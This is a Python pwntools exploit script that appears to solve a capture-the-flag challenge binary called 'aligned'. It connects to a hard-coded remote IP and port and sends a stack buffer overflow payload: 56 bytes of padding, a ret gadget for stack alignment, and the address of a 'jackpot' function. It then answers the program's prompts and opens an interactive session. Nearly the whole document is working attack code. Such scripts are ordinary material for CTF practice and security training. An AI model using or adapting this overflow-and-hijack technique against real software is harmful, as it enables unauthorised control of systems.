#!/usr/bin/env python3
from pwn import *

exe = ELF("./aligned")
context.binary = exe

# Usage examples:
#   ./solve.py                → remote (default)
#   ./solve.py LOCAL          → local process
#   ./solve.py LOCAL GDB      → local + gdb attach


def conn():
    if args.LOCAL:
        r = process([exe.path])
        if args.GDB:
            gdb.attach(r, gdbscript=gdbscript)
    else:
        r = remote("194.164.148.36", 13372)
    return r


gdbscript = """
# Examples:
# b *main
# b *main+0x123
# ni
# c
continue
""".strip()

# Shortcuts (after io = conn())
s = lambda x: io.send(x)  # send raw bytes
sl = lambda x: io.sendline(x)  # send + \n
sa = lambda x, y: io.sendafter(x, y)  # wait for x → send y
sla = lambda x, y: io.sendlineafter(x, y)  # wait for x → sendline y
ru = lambda x: io.recvuntil(x)  # recv until x (include x)
rv = lambda n: io.recv(n)  # recv exactly n bytes
rl = lambda: io.recvline()  # recv until \n
ra = lambda: io.recvall()  # recv everything left

io = None


def main():
    global io
    io = conn()

    # ────── exploit starts here ──────
    ru(b"Bring a lucky charm: ")

    rop = ROP(exe)
    ret = rop.ret.address      # stack alignment gadget
    jackpot = exe.symbols["jackpot"]

    payload = b"A" * 56        # charm[32] + padding to saved RIP
    payload += p64(ret)        # stack alignment
    payload += p64(jackpot)    # ret2win
    s(payload)

    ru(b"Place your bet: ")
    sl(b"1")

    ru(b"Pick a number")
    sl(b"1")

    io.interactive()


if __name__ == "__main__":
    main()
